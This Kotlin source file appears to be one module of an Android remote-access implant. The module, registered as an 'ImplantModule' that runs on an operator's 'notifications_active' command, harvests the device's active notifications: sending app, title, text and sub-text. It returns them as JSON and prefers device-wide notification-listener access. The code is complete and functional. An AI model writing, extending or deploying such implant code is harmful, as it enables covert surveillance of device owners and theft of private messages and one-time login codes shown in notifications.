package com.platform.agent.modules

import android.app.NotificationManager
import android.content.Context
import android.os.Build
import com.platform.agent.notifications.PlatformNotificationListener
import org.json.JSONArray
import org.json.JSONObject

object NotificationsActiveModule : ImplantModule {
    override val commandName = "notifications_active"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val limit = params.optInt("limit", 50).coerceIn(1, 100)

        // Prefer full NotificationListenerService when the operator enabled it.
        if (PlatformNotificationListener.isConnected()) {
            return PlatformNotificationListener.listActive(limit)
        }
        val fromListener = PlatformNotificationListener.listActive(limit)
        if (fromListener.optBoolean("ok", false) && fromListener.optInt("count", 0) > 0) {
            return fromListener
        }

        if (Build.VERSION.SDK_INT < 23) {
            return JSONObject().put("ok", false).put("error", "requires_api_23")
        }
        return try {
            val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            val arr = JSONArray()
            val notifs = nm.activeNotifications
            for ((idx, sbn) in notifs.withIndex()) {
                if (idx >= limit) break
                val n = sbn.notification
                val extras = n.extras
                arr.put(
                    JSONObject()
                        .put("key", sbn.key)
                        .put("package", sbn.packageName)
                        .put("id", sbn.id)
                        .put("tag", sbn.tag ?: "")
                        .put("post_time", sbn.postTime)
                        .put("is_ongoing", sbn.isOngoing)
                        .put("is_clearable", sbn.isClearable)
                        .put("title", extras?.getCharSequence(android.app.Notification.EXTRA_TITLE)?.toString() ?: "")
                        .put("text", extras?.getCharSequence(android.app.Notification.EXTRA_TEXT)?.toString() ?: "")
                        .put("sub_text", extras?.getCharSequence(android.app.Notification.EXTRA_SUB_TEXT)?.toString() ?: "")
                        .put("channel_id", if (Build.VERSION.SDK_INT >= 26) n.channelId ?: "" else "")
                )
            }
            JSONObject()
                .put("ok", true)
                .put("listener_connected", false)
                .put("count", arr.length())
                .put("notifications", arr)
                .put(
                    "hint",
                    "Enable Notification access for Platform Agent for device-wide notifications"
                )
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "permission_denied")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "notifications_failed")
        }
    }
}
